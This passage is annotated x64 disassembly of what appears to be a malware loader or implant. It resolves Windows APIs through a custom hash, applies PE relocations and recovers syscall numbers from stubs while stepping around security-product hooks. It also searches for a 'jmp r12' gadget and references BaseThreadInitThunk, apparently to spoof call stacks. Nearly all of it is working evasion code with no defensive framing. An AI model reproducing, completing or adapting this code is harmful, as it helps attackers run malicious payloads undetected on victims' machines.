.L14da:
    call rax
.L14dc:
    mov rcx, rax
.L14df:
    xor eax, eax
.L14e1:
    test rcx, rcx
.L14e4:
    je short .L14f0
.L14e6:
    mov rdx, qword ptr [rsp + 0x28]
.L14eb:
    call .L12b0
.L14f0:
    add rsp, 0x38
.L14f4:
    pop rbx
.L14f5:
    pop r12
.L14f7:
    ret
.L14f8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1500:
    mov r8, qword ptr [rcx]
.L1503:
    mov edx, 0x5775ba57   /* API hash 0x5775ba57 -> RtlLookupFunctionEntry */
.L1508:
    mov rbx, rcx
.L150b:
    call .Lf50
.L1510:
    mov qword ptr [rbx + 0xe8], rax
.L1517:
    jmp short .L14c6
.L1519:
    nop
.L151a:
    nop
.L151b:
    nop
.L151c:
    nop
.L151d:
    nop
.L151e:
    nop
.L151f:
    nop
.L1520:
    test rcx, rcx
.L1523:
    je .L1710
.L1529:
    test rdx, rdx
.L152c:
    je .L1710
.L1532:
    push rbp
.L1533:
    xor r9d, r9d
.L1536:
    mov rbp, rsp
.L1539:
    push rdi
.L153a:
    push rsi
.L153b:
    push rbx
.L153c:
    and rsp, 0xfffffffffffffff0
.L1540:
    sub rsp, 0xe0
.L1547:
    movzx eax, byte ptr [rcx]
.L154a:
    test al, al
.L154c:
    je .L1720
.L1552:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1558:
    add r9, 1
.L155c:
    cmp byte ptr [rcx + r9], 0
.L1561:
    jne short .L1558
.L1563:
    movzx r8d, byte ptr [rdx]
.L1567:
    movsxd rsi, r9d
.L156a:
    test r8b, r8b
.L156d:
    je .L1740
.L1573:
    xor r9d, r9d
.L1576:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L1580:
    add r9, 1
.L1584:
    cmp byte ptr [rdx + r9], 0
.L1589:
    jne short .L1580
.L158b:
    mov r10d, r9d
.L158e:
    mov r11, rsp
.L1591:
    test esi, esi
.L1593:
    jle short .L15bf
.L1595:
    xor r9d, r9d
.L1598:
    mov r11, rsp
.L159b:
    jmp short .L15a5
.L159d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L15a0:
    movzx eax, byte ptr [rcx + r9]
.L15a5:
    lea edi, [rax - 0x41]
.L15a8:
    lea ebx, [rax + 0x20]
.L15ab:
    cmp dil, 0x1a
.L15af:
    cmovb eax, ebx
.L15b2:
    mov byte ptr [r11 + r9], al
.L15b6:
    add r9, 1
.L15ba:
    cmp esi, r9d
.L15bd:
    jg short .L15a0
.L15bf:
    test r10d, r10d
.L15c2:
    jle .L1750
.L15c8:
    lea edi, [r10 - 1]
.L15cc:
    xor eax, eax
.L15ce:
    lea rbx, [rsp + 0x70]
.L15d3:
    jmp short .L15e1
.L15d5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L15d8:
    movzx r8d, byte ptr [rdx + rax + 1]
.L15de:
    mov rax, rcx
.L15e1:
    lea r9d, [r8 - 0x41]
.L15e5:
    lea ecx, [r8 + 0x20]
.L15e9:
    cmp r9b, 0x1a
.L15ed:
    cmovb r8d, ecx
.L15f1:
    lea rcx, [rax + 1]
.L15f5:
    mov byte ptr [rbx + rax], r8b
.L15f9:
    cmp rdi, rax
.L15fc:
    jne short .L15d8
.L15fe:
    movsxd r9, r10d
.L1601:
    mov byte ptr [rsp + rsi], 0
.L1605:
    mov rcx, rbx
.L1608:
    mov rdx, r11
.L160b:
    mov byte ptr [rsp + r9 + 0x70], 0
.L1611:
    jmp short .L1621
.L1613:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1618:
    cmp al, r8b
.L161b:
    jne .L16f0
.L1621:
    movzx eax, byte ptr [rdx]
.L1624:
    add rdx, 1
.L1628:
    add rcx, 1
.L162c:
    movzx r8d, byte ptr [rcx - 1]
.L1631:
    test al, al
.L1633:
    jne short .L1618
.L1635:
    movzx eax, r8b
.L1639:
    neg eax
.L163b:
    mov r9d, 1
.L1641:
    test eax, eax
.L1643:
    je short .L16a2
.L1645:
    movzx r8d, byte ptr [rsp + 0x70]
.L164b:
    test r8b, r8b
.L164e:
    je short .L16a2
.L1650:
    movzx r10d, byte ptr [rsp]
.L1655:
    test r10b, r10b
.L1658:
    je short .L16a2
.L165a:
    mov eax, r10d
.L165d:
    mov r9, r11
.L1660:
    jmp short .L1675
.L1662:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1668:
    movzx eax, byte ptr [r9 + 1]
.L166d:
    add r9, 1
.L1671:
    test al, al
.L1673:
    je short .L16be
.L1675:
    cmp r8b, al
.L1678:
    jne short .L1668
.L167a:
    mov rax, r9
.L167d:
    mov ecx, r8d
.L1680:
    mov rdx, rbx
.L1683:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1688:
    add rax, 1
.L168c:
    add rdx, 1
.L1690:
    cmp byte ptr [rax - 1], cl
.L1693:
    jne short .L1668
.L1695:
    movzx ecx, byte ptr [rdx]
.L1698:
    test cl, cl
.L169a:
    jne short .L1688
.L169c:
    mov r9d, 1
.L16a2:
    lea rsp, [rbp - 0x18]
.L16a6:
    mov eax, r9d
.L16a9:
    pop rbx
.L16aa:
    pop rsi
.L16ab:
    pop rdi
.L16ac:
    pop rbp
.L16ad:
    ret
.L16ae:
    .byte 0x66,0x90   /* nop */
.L16b0:
    movzx r8d, byte ptr [rbx + 1]
.L16b5:
    add rbx, 1
.L16b9:
    test r8b, r8b
.L16bc:
    je short .L16f8
.L16be:
    cmp r10b, r8b
.L16c1:
    jne short .L16b0
.L16c3:
    mov rax, rbx
.L16c6:
    mov ecx, r10d
.L16c9:
    mov rdx, r11
.L16cc:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L16d0:
    add rax, 1
.L16d4:
    add rdx, 1
.L16d8:
    cmp byte ptr [rax - 1], cl
.L16db:
    jne short .L16b0
.L16dd:
    movzx ecx, byte ptr [rdx]
.L16e0:
    test cl, cl
.L16e2:
    jne short .L16d0
.L16e4:
    jmp short .L169c
.L16e6:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L16f0:
    sub eax, r8d
.L16f3:
    jmp .L163b
.L16f8:
    lea rsp, [rbp - 0x18]
.L16fc:
    xor r9d, r9d
.L16ff:
    pop rbx
.L1700:
    mov eax, r9d
.L1703:
    pop rsi
.L1704:
    pop rdi
.L1705:
    pop rbp
.L1706:
    ret
.L1707:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1710:
    xor r9d, r9d
.L1713:
    mov eax, r9d
.L1716:
    ret
.L1717:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1720:
    movzx r8d, byte ptr [rdx]
.L1724:
    xor esi, esi
.L1726:
    xor r10d, r10d
.L1729:
    mov r11, rsp
.L172c:
    lea rbx, [rsp + 0x70]
.L1731:
    test r8b, r8b
.L1734:
    jne .L1573
.L173a:
    jmp .L15fe
.L173f:
    nop
.L1740:
    xor r10d, r10d
.L1743:
    test r9d, r9d
.L1746:
    jg .L1595
.L174c:
    mov r11, rsp
.L174f:
    nop
.L1750:
    lea rbx, [rsp + 0x70]
.L1755:
    jmp .L15fe
.L175a:
    nop
.L175b:
    nop
.L175c:
    nop
.L175d:
    nop
.L175e:
    nop
.L175f:
    nop
.L1760:
    mov eax, dword ptr [rcx + 0xb4]
.L1766:
    test eax, eax
.L1768:
    je .L17f0
.L176e:
    push rbx
.L176f:
    mov r8, qword ptr [rdx]
.L1772:
    mov rbx, rdx
.L1775:
    mov r11d, dword ptr [rcx + 0xb0]
.L177c:
    add r11, r8
.L177f:
    mov eax, dword ptr [r11 + 4]
.L1783:
    test eax, eax
.L1785:
    je short .L17e8
.L1787:
    mov rdx, r8
.L178a:
    sub rdx, qword ptr [rcx + 0x30]
.L178e:
    .byte 0x66,0x90   /* nop */
.L1790:
    mov r10d, eax
.L1793:
    mov r9d, dword ptr [r11]
.L1796:
    lea rax, [r11 + 8]
.L179a:
    lea rcx, [r10 - 8]
.L179e:
    add r9, r8
.L17a1:
    mov r8, rcx
.L17a4:
    and r8, 0xfffffffffffffffe
.L17a8:
    add r8, rax
.L17ab:
    shr rcx, 1
.L17ae:
    je short .L17d2
.L17b0:
    movzx ecx, byte ptr [rax + 1]
.L17b4:
    and ecx, 0xfffffff0
.L17b7:
    cmp cl, 0xa0
.L17ba:
    jne short .L17c9
.L17bc:
    movzx ecx, word ptr [rax]
.L17bf:
    and ecx, 0xfff
.L17c5:
    add qword ptr [rcx + r9], rdx
.L17c9:
    add rax, 2
.L17cd:
    cmp rax, r8
.L17d0:
    jne short .L17b0
.L17d2:
    add r11, r10
.L17d5:
    mov eax, dword ptr [r11 + 4]
.L17d9:
    test eax, eax
.L17db:
    je short .L17e8
.L17dd:
    mov r8, qword ptr [rbx]
.L17e0:
    jmp short .L1790
.L17e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L17e8:
    pop rbx
.L17e9:
    ret
.L17ea:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L17f0:
    ret
.L17f1:
    nop
.L17f2:
    nop
.L17f3:
    nop
.L17f4:
    nop
.L17f5:
    nop
.L17f6:
    nop
.L17f7:
    nop
.L17f8:
    nop
.L17f9:
    nop
.L17fa:
    nop
.L17fb:
    nop
.L17fc:
    nop
.L17fd:
    nop
.L17fe:
    nop
.L17ff:
    nop
.L1800:
    cmp byte ptr [rcx - 1], 0xcc
.L1804:
    je short .L184e
.L1806:
    test r8d, r8d
.L1809:
    je short .L1828
.L180b:
    movzx r8d, byte ptr [rcx + 3]
.L1810:
    movzx r9d, byte ptr [rcx]
.L1814:
    cmp r8b, 0xe9
.L1818:
    je short .L1820
.L181a:
    cmp r9b, 0xe9
.L181e:
    jne short .L1858
.L1820:
    add edx, 1
.L1823:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1828:
    mov rax, rcx
.L182b:
    movzx r8d, byte ptr [rcx - 0x1d]
.L1830:
    sub rcx, 0x20
.L1834:
    movzx r9d, byte ptr [rax - 0x20]
.L1839:
    cmp r8b, 0xe9
.L183d:
    je short .L1845
.L183f:
    cmp r9b, 0xe9
.L1843:
    jne short .L1858
.L1845:
    add edx, 1
.L1848:
    cmp byte ptr [rax - 0x21], 0xcc
.L184c:
    jne short .L1828
.L184e:
    xor eax, eax
.L1850:
    ret
.L1851:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L1858:
    xor eax, eax
.L185a:
    cmp r9b, 0x4c
.L185e:
    je short .L1868
.L1860:
    ret
.L1861:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L1868:
    cmp byte ptr [rcx + 1], 0x8b
.L186c:
    jne short .L1860
.L186e:
    cmp byte ptr [rcx + 2], 0xd1
.L1872:
    jne short .L184e
.L1874:
    cmp r8b, 0xb8
.L1878:
    jne short .L184e
.L187a:
    cmp byte ptr [rcx + 6], 0
.L187e:
    jne short .L1860
.L1880:
    movzx eax, byte ptr [rcx + 5]
.L1884:
    shl eax, 8
.L1887:
    mov r8d, eax
.L188a:
    movzx eax, byte ptr [rcx + 4]
.L188e:
    or eax, r8d
.L1891:
    add eax, edx
.L1893:
    ret
.L1894:
    nop
.L1895:
    nop
.L1896:
    nop
.L1897:
    nop
.L1898:
    nop
.L1899:
    nop
.L189a:
    nop
.L189b:
    nop
.L189c:
    nop
.L189d:
    nop
.L189e:
    nop
.L189f:
    nop
/* custom 32-bit API-name hash (case-sensitive export name) */
.L18a0:
    movzx eax, byte ptr [rcx]
.L18a3:
    test al, al
.L18a5:
    je short .L18f0
.L18a7:
    mov r8d, 0x10
.L18ad:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L18b0:
    movsx edx, al
.L18b3:
    add rcx, 1
.L18b7:
    lea eax, [rdx + r8]
.L18bb:
    mov edx, eax
.L18bd:
    shr edx, 8
.L18c0:
    add eax, edx
.L18c2:
    mov r8d, eax
.L18c5:
    shl r8d, 7
.L18c9:
    xor r8d, eax
.L18cc:
    movzx eax, byte ptr [rcx]
.L18cf:
    test al, al
.L18d1:
    jne short .L18b0
.L18d3:
    mov eax, r8d
.L18d6:
    xor eax, 9
.L18d9:
    add r8d, eax
.L18dc:
    mov eax, r8d
.L18df:
    shl eax, 0xd
.L18e2:
    xor eax, r8d
.L18e5:
    mov r8d, eax
.L18e8:
    shr r8d, 0x13
.L18ec:
    add eax, r8d
.L18ef:
    ret
.L18f0:
    mov eax, 0x52029
.L18f5:
    ret
.L18f6:
    nop
.L18f7:
    nop
.L18f8:
    nop
.L18f9:
    nop
.L18fa:
    nop
.L18fb:
    nop
.L18fc:
    nop
.L18fd:
    nop
.L18fe:
    nop
.L18ff:
    nop
.L1900:
    push rsi
.L1901:
    push rbx
.L1902:
    mov ebx, edx
.L1904:
    sub rsp, 0x28
.L1908:
    test ebx, ebx
.L190a:
    je short .L1970
.L190c:
    mov rsi, rcx
.L190f:
    call .L1270
.L1914:
    xor ecx, ecx
.L1916:
    mov edx, 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L191b:
    mov r8, rax
.L191e:
    call .Lf50
.L1923:
    lea r8d, [rbx + 1]
.L1927:
    mov rdx, qword ptr gs:[0x30]
.L1930:
    mov rdx, qword ptr [rdx + 0x60]
.L1934:
    mov rcx, qword ptr [rdx + 0x30]
.L1938:
    mov edx, 8
.L193d:
    call rax
.L193f:
    test rsi, rsi
.L1942:
    je short .L1960
.L1944:
    test rax, rax
.L1947:
    je short .L1970
.L1949:
    xor edx, edx
.L194b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1950:
    movzx ecx, byte ptr [rsi + rdx]
.L1954:
    mov byte ptr [rax + rdx], cl
.L1957:
    add rdx, 1
.L195b:
    cmp rbx, rdx
.L195e:
    jne short .L1950
.L1960:
    add rsp, 0x28
.L1964:
    pop rbx
.L1965:
    pop rsi
.L1966:
    ret
.L1967:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1970:
    add rsp, 0x28
.L1974:
    xor eax, eax
.L1976:
    pop rbx
.L1977:
    pop rsi
.L1978:
    ret
.L1979:
    nop
.L197a:
    nop
.L197b:
    nop
.L197c:
    nop
.L197d:
    nop
.L197e:
    nop
.L197f:
    nop
.L1980:
    sub rsp, 0x28
.L1984:
    test rcx, rcx
.L1987:
    je short .L19f0
.L1989:
    call .L2c70
.L198e:
    add eax, eax
.L1990:
    sub eax, 1
.L1993:
    mov r8d, 0x10
.L1999:
    lea r9, [rcx + rax + 1]
.L199e:
    .byte 0x66,0x90   /* nop */
.L19a0:
    movzx eax, byte ptr [rcx]
.L19a3:
    cmp al, 0x60
.L19a5:
    lea edx, [rax - 0x20]
.L19a8:
    cmova eax, edx
.L19ab:
    add rcx, 1
.L19af:
    movzx edx, al
.L19b2:
    lea eax, [rdx + r8]
.L19b6:
    mov edx, eax
.L19b8:
    shr edx, 8
.L19bb:
    add eax, edx
.L19bd:
    mov r8d, eax
.L19c0:
    shl r8d, 7
.L19c4:
    xor r8d, eax
.L19c7:
    cmp rcx, r9
.L19ca:
    jne short .L19a0
.L19cc:
    mov eax, r8d
.L19cf:
    add rsp, 0x28
.L19d3:
    xor eax, 9
.L19d6:
    add eax, r8d
.L19d9:
    mov r8d, eax
.L19dc:
    shl r8d, 0xd
.L19e0:
    xor eax, r8d
.L19e3:
    mov r8d, eax
.L19e6:
    shr r8d, 0x13
.L19ea:
    add eax, r8d
.L19ed:
    ret
.L19ee:
    .byte 0x66,0x90   /* nop */
.L19f0:
    xor eax, eax
.L19f2:
    jmp short .L1990
.L19f4:
    nop
.L19f5:
    nop
.L19f6:
    nop
.L19f7:
    nop
.L19f8:
    nop
.L19f9:
    nop
.L19fa:
    nop
.L19fb:
    nop
.L19fc:
    nop
.L19fd:
    nop
.L19fe:
    nop
.L19ff:
    nop
.L1a00:
    push r13
.L1a02:
    mov eax, 0x2b
.L1a07:
    mov r13, rcx
.L1a0a:
    push r12
.L1a0c:
    mov r12, rdx
.L1a0f:
    push rsi
.L1a10:
    mov rcx, r12
.L1a13:
    push rbx
.L1a14:
    sub rsp, 0x38
.L1a18:
    lea rdx, [rsp + 0x2e]
.L1a1d:
    mov word ptr [rsp + 0x2e], ax
.L1a22:
    call .L2bf0
.L1a27:
    mov rbx, rax
.L1a2a:
    lea rcx, [rax + 3]
.L1a2e:
    call .L2af0
.L1a33:
    sub ebx, r12d
.L1a36:
    mov byte ptr [r12 + rbx], 0
.L1a3b:
    test r12, r12
.L1a3e:
    je short .L1a53
.L1a40:
    mov rdx, r12
.L1a43:
    mov rcx, r13
.L1a46:
    mov rsi, rax
.L1a49:
    call .Lc80
.L1a4e:
    test rax, rax
.L1a51:
    jne short .L1a60
.L1a53:
    add rsp, 0x38
.L1a57:
    xor eax, eax
.L1a59:
    pop rbx
.L1a5a:
    pop rsi
.L1a5b:
    pop r12
.L1a5d:
    pop r13
.L1a5f:
    ret
.L1a60:
    add rsp, 0x38
.L1a64:
    mov esi, esi
.L1a66:
    pop rbx
.L1a67:
    add rax, rsi
.L1a6a:
    pop rsi
.L1a6b:
    pop r12
.L1a6d:
    pop r13
.L1a6f:
    ret
.L1a70:
    push rbp
.L1a71:
    mov rbp, rsp
.L1a74:
    push r15
.L1a76:
    mov r15, rcx
.L1a79:
    push r14
.L1a7b:
    push r13
.L1a7d:
    push r12
.L1a7f:
    push rdi
.L1a80:
    push rsi
.L1a81:
    push rbx
.L1a82:
    and rsp, 0xfffffffffffffff0
.L1a86:
    sub rsp, 0xf0
.L1a8d:
    mov rcx, qword ptr [rdx + 8]
.L1a91:
    mov qword ptr [rbp + 0x18], rdx
.L1a95:
    mov qword ptr [rbp + 0x20], r8
.L1a99:
    cmp ecx, 0xb
.L1a9c:
    jg short .L1ad1
.L1a9e:
    mov edx, 0xb
.L1aa3:
    movsxd r8, ecx
.L1aa6:
    mov rax, qword ptr [rbp + 0x18]
.L1aaa:
    mov rsi, qword ptr [rbp + 0x18]
.L1aae:
    sub edx, ecx
.L1ab0:
    add rdx, r8
.L1ab3:
    lea rax, [rax + r8*8]
.L1ab7:
    lea rdx, [rsi + rdx*8 + 8]
.L1abc:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L1ac0:
    mov qword ptr [rax + 0x10], 0
.L1ac8:
    add rax, 8
.L1acc:
    cmp rdx, rax
.L1acf:
    jne short .L1ac0
.L1ad1:
    mov rax, qword ptr [rbp + 0x20]
.L1ad5:
    cmp qword ptr [r15 + 0xf0], 0
.L1add:
    mov dword ptr [rax], 0
.L1ae3:
    je .L1fa0
.L1ae9:
    cmp qword ptr [r15 + 0xf8], 0
.L1af1:
    je .L1ec0
.L1af7:
    lea rax, [r15 + 0x208]
.L1afe:
    cmp qword ptr [r15 + 0x1f0], 0
.L1b06:
    mov qword ptr [rsp + 0x38], rax
.L1b0b:
    je .L1ef0
.L1b11:
    mov rdx, qword ptr [r15 + 0xf0]
.L1b18:
    mov esi, 8
.L1b1d:
    test rdx, rdx
.L1b20:
    je short .L1b30
.L1b22:
    mov rcx, r15
.L1b25:
    call .L14b0
.L1b2a:
    mov esi, eax
.L1b2c:
    add rsi, 8
.L1b30:
    mov qword ptr [rsp + 0x48], 8
.L1b39:
    mov rdx, qword ptr [r15 + 0xf8]
.L1b40:
    test rdx, rdx
.L1b43:
    je short .L1b59
.L1b45:
    mov rcx, r15
.L1b48:
    call .L14b0
.L1b4d:
    mov r13d, eax
.L1b50:
    lea rax, [r13 + 8]
.L1b54:
    mov qword ptr [rsp + 0x48], rax
.L1b59:
    mov qword ptr [rsp + 0x40], 8
.L1b62:
    mov rdx, qword ptr [r15 + 0x208]
.L1b69:
    test rdx, rdx
.L1b6c:
    je short .L1b82
.L1b6e:
    mov rcx, r15
.L1b71:
    call .L14b0
.L1b76:
    mov r14d, eax
.L1b79:
    lea rax, [r14 + 8]
.L1b7d:
    mov qword ptr [rsp + 0x40], rax
.L1b82:
    mov r10d, dword ptr [r15 + 0x218]
.L1b89:
    add rsi, qword ptr [rsp + 0x48]
.L1b8e:
    add rsi, qword ptr [rsp + 0x40]
.L1b93:
    test r10d, r10d
.L1b96:
    jle short .L1bd0
.L1b98:
    xor ebx, ebx
.L1b9a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1ba0:
    mov rdx, qword ptr [r15 + rbx*8 + 0x220]
.L1ba8:
    mov eax, 8
.L1bad:
    test rdx, rdx
.L1bb0:
    je short .L1bc0
.L1bb2:
    mov rcx, r15
.L1bb5:
    call .L14b0
.L1bba:
    mov eax, eax
.L1bbc:
    add rax, 8
.L1bc0:
    add rsi, rax
.L1bc3:
    add rbx, 1
.L1bc7:
    cmp dword ptr [r15 + 0x218], ebx
.L1bce:
    jg short .L1ba0
.L1bd0:
    mov edx, esi
.L1bd2:
    xor ecx, ecx
.L1bd4:
    call .L1900
.L1bd9:
    mov r9d, dword ptr [r15 + 0x218]
.L1be0:
    mov r12, rax
.L1be3:
    mov rbx, rax
.L1be6:
    test r9d, r9d
.L1be9:
    je short .L1c46
.L1beb:
    jle short .L1c46
.L1bed:
    lea r13, [r15 + 0x220]
.L1bf4:
    xor edi, edi
.L1bf6:
    xor ebx, ebx
.L1bf8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1c00:
    mov rdx, qword ptr [r13]
.L1c04:
    mov r14d, 8
.L1c0a:
    test rdx, rdx
.L1c0d:
    je short .L1c1e
.L1c0f:
    mov rcx, r15
.L1c12:
    call .L14b0
.L1c17:
    mov r14d, eax
.L1c1a:
    add r14, 8
.L1c1e:
    lea rcx, [r12 + rbx]
.L1c22:
    mov rdx, r13
.L1c25:
    mov r8d, 8
.L1c2b:
    add rbx, r14
.L1c2e:
    call .L2b40
.L1c33:
    add edi, 1
.L1c36:
    add r13, 8
.L1c3a:
    cmp dword ptr [r15 + 0x218], edi
.L1c41:
    jg short .L1c00
.L1c43:
    add rbx, r12
.L1c46:
    mov rdx, qword ptr [rsp + 0x38]
.L1c4b:
    mov rcx, rbx
.L1c4e:
    mov r8d, 8
.L1c54:
    lea r14, [rsp + 0x70]
.L1c59:
    call .L2b40
.L1c5e:
    mov rdi, qword ptr [rsp + 0x40]
.L1c63:
    lea rdx, [r15 + 0xf8]
.L1c6a:
    mov r8d, 8
.L1c70:
    lea rcx, [rbx + rdi]
.L1c74:
    call .L2b40
.L1c79:
    mov r13, qword ptr [rsp + 0x48]
.L1c7e:
    lea rdx, [r15 + 0xf0]
.L1c85:
    mov r8d, 8
.L1c8b:
    add r13, rdi
.L1c8e:
    lea rdi, [rsp + 0x58]
.L1c93:
    lea rcx, [rbx + r13]
.L1c97:
    call .L2b40
.L1c9c:
    mov eax, 0xffffff02
.L1ca1:
    mov qword ptr [rsp + 0x48], rdi
.L1ca6:
    mov rbx, qword ptr [r15 + 0x210]
.L1cad:
    mov word ptr [rsp + 0x58], ax
.L1cb2:
    lea rax, [rsp + 0x5b]
.L1cb7:
    lea rdi, [rsp + 0x68]
.L1cbc:
    mov edx, 0xffffff02
.L1cc1:
    mov qword ptr [rsp + 0x98], rax
.L1cc9:
    lea rax, [rsp + 0x5e]
.L1cce:
    mov ecx, 0xffffff02
.L1cd3:
    mov r9, rdi
.L1cd6:
    mov r8d, 0xffffff02
.L1cdc:
    mov qword ptr [rsp + 0xa0], rax
.L1ce4:
    lea rax, [rsp + 0x61]
.L1ce9:
    mov rdi, rbx
.L1cec:
    mov qword ptr [rsp + 0xa8], rax
.L1cf4:
    lea rax, [rsp + 0x64]
.L1cf9:
    mov qword ptr [rsp + 0xb0], rax
.L1d01:
    mov rax, qword ptr [r15 + 0x10]
.L1d05:
    mov byte ptr [rsp + 0x5a], 0xe3
.L1d0a:
    mov qword ptr [rsp + 0x78], rax
.L1d0f:
    mov rax, qword ptr [r15 + 8]
.L1d13:
    mov word ptr [rsp + 0x5b], dx
.L1d18:
    mov qword ptr [rsp + 0x80], rax
.L1d20:
    mov rax, qword ptr [r15]
.L1d23:
    mov byte ptr [rsp + 0x5d], 0xe5
.L1d28:
    mov qword ptr [rsp + 0x88], rax
.L1d30:
    lea rax, [rsp + 0x90]
.L1d38:
    mov word ptr [rsp + 0x5e], cx
.L1d3d:
    mov rbx, rax
.L1d40:
    mov byte ptr [rsp + 0x60], 0xe7
.L1d45:
    mov word ptr [rsp + 0x61], r8w
.L1d4b:
    mov byte ptr [rsp + 0x63], 0xe6
.L1d50:
    mov dword ptr [rsp + 0x64], 0xe4ff4103
.L1d58:
    mov qword ptr [rsp + 0x68], 0
.L1d61:
    mov qword ptr [rsp + 0x40], rsi
.L1d66:
    test rdi, rdi
.L1d69:
    jne short .L1d7c
.L1d6b:
    add r14, 8
.L1d6f:
    cmp rbx, r14
.L1d72:
    je short .L1db0
.L1d74:
    mov rdi, qword ptr [r14]
.L1d77:
    test rdi, rdi
.L1d7a:
    je short .L1d6b
.L1d7c:
    mov rax, qword ptr [rsp + 0x48]
.L1d81:
    xor r13d, r13d
.L1d84:
    movzx r8d, byte ptr [rax]
.L1d88:
    lea rdx, [rax + 1]
.L1d8c:
    mov rcx, rdi
.L1d8f:
    call .L1080
.L1d94:
    mov rdx, qword ptr [rsp + 0x68]
.L1d99:
    test rdx, rdx
.L1d9c:
    jne short .L1df0
.L1d9e:
    add r13, 1
.L1da2:
    cmp r13, 5
.L1da6:
    je short .L1d6b
.L1da8:
    mov rax, qword ptr [rbx + r13*8]
.L1dac:
    jmp short .L1d84
.L1dae:
    .byte 0x66,0x90   /* nop */
.L1db0:
    xor r13d, r13d
.L1db3:
    test r12, r12
.L1db6:
    je short .L1dd5
.L1db8:
    mov rax, qword ptr gs:[0x30]
.L1dc1:
    mov rax, qword ptr [rax + 0x60]
.L1dc5:
    mov r8, r12
.L1dc8:
    xor edx, edx
.L1dca:
    mov rcx, qword ptr [rax + 0x30]
.L1dce:
    call qword ptr [r15 + 0xc8]
.L1dd5:
    lea rsp, [rbp - 0x38]
.L1dd9:
    mov rax, r13
.L1ddc:
    pop rbx
.L1ddd:
    pop rsi
.L1dde:
    pop rdi
.L1ddf:
    pop r12
.L1de1:
    pop r13
.L1de3:
    pop r14
.L1de5:
    pop r15
.L1de7:
    pop rbp
.L1de8:
    ret
.L1de9:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L1df0:
    mov rax, qword ptr [rbp + 0x20]
.L1df4:
    mov rcx, r15
.L1df7:
    mov rdi, r9
.L1dfa:
    mov rsi, qword ptr [rsp + 0x40]
.L1dff:
    mov dword ptr [rax], 1
.L1e05:
    call .L14b0
.L1e0a:
    xor ecx, ecx
.L1e0c:
    mov qword ptr [rsp + 0xc0], 0
.L1e18:
    mov qword ptr [rsp + 0xd8], 0
.L1e24:
    mov ebx, eax
.L1e26:
    movsxd rax, r13d
.L1e29:
    lea rdx, [rsi + rbx + 8]
.L1e2e:
    mov qword ptr [rsp + 0xd0], rax
.L1e36:
    mov qword ptr [rsp + 0xe0], rdx
.L1e3e:
    mov qword ptr [rsp + 0xc8], rax
.L1e46:
    call .L1900
.L1e4b:
    mov rdx, rdi
.L1e4e:
    mov r8d, 8
.L1e54:
    mov rcx, rax
.L1e57:
    mov qword ptr [rsp + 0xd8], rax
.L1e5f:
    call .L2b40
.L1e64:
    mov rax, qword ptr [rsp + 0xd8]
.L1e6c:
    mov r8, rsi
.L1e6f:
    mov rdx, r12
.L1e72:
    lea rcx, [rbx + rax + 8]
.L1e77:
    call .L2b40
.L1e7c:
    mov rcx, qword ptr [rbp + 0x18]
.L1e80:
    lea rdx, [rsp + 0xc0]
.L1e88:
    call .L188
.L1e8d:
    mov r8, qword ptr [rsp + 0xd8]
.L1e95:
    xor edx, edx
.L1e97:
    mov r13, rax
.L1e9a:
    mov rax, qword ptr gs:[0x30]
.L1ea3:
    mov rax, qword ptr [rax + 0x60]
.L1ea7:
    mov rcx, qword ptr [rax + 0x30]
.L1eab:
    call qword ptr [r15 + 0xc8]
.L1eb2:
    jmp .L1db3
.L1eb7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1ec0:
    mov r8, qword ptr [r15 + 8]
.L1ec4:
    mov edx, 0x97ad5c6a   /* API hash 0x97ad5c6a -> BaseThreadInitThunk */
.L1ec9:
    mov rcx, r15
.L1ecc:
    call .Lf50
.L1ed1:
    mov qword ptr [r15 + 0xf8], rax
.L1ed8:
    mov rcx, rax
.L1edb:
    call .L13b0
.L1ee0:
    mov qword ptr [r15 + 0xf8], rax
.L1ee7:
    jmp .L1af7
.L1eec:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L1ef0:
    mov r8, qword ptr [r15]
.L1ef3:
    mov edx, 0xbc61eedd   /* API hash 0xbc61eedd -> NtQueryInformationThread */
.L1ef8:
    mov rcx, r15
